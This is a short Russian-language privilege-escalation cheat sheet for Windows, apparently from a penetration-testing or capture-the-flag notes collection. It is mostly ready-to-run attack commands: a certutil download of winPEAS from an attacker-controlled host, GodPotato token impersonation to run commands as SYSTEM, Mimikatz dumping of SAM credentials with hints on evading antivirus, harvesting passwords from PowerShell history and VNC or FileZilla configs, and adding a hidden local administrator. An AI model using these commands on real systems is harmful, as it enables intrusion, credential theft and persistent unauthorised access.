[← назад](README.md)

# Windows Privilege Escalation

## Автоматический энум
```
certutil -urlcache -split -f http://<attacker-ip>:8000/winPEASx64.exe C:\Users\Public\winPEASx64.exe
```

## Права текущего токена
```
whoami /priv
```
`SeImpersonatePrivilege` включён → потенциал для Potato-family эксплойтов
(JuicyPotato/RoguePotato/GodPotato — в зависимости от версии ОС/.NET).

## GodPotato (локальный privesc через impersonation)
```
put GodPotato-NET4.exe        # через smbclient или evil-winrm upload
.\GodPotato-NET4.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\system.txt"
.\GodPotato-NET4.exe -cmd "cmd /c whoami"
```

## Mimikatz — дамп SAM / креды из памяти
```
.\mimikatz.exe "privilege::debug" "lsadump::sam" "exit"
```
(Для полноценного дампа LSASS — `sekurlsa::logonpasswords`, но требует
соответствующих прав/не детектиться AV.)

## Поиск креды в истории PowerShell
```
type C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```
Часто там остаются креды, использованные ранее в сессии (например для
`runas`/подключения к другому сервису).

## Поиск паролей сервисов
- VNC в реестре — часто plaintext.
- FileZilla Server config:
  `C:\Program Files\FileZilla Server\FileZilla Server.xml` или
  `C:\xampp\FileZilla Server\FileZilla Server.xml` (MD5 или plaintext в
  зависимости от версии).

## Добавление собственного администратора (если уже есть code exec)
```
net user <username> <password> /add
net localgroup administrators <username> /add
```
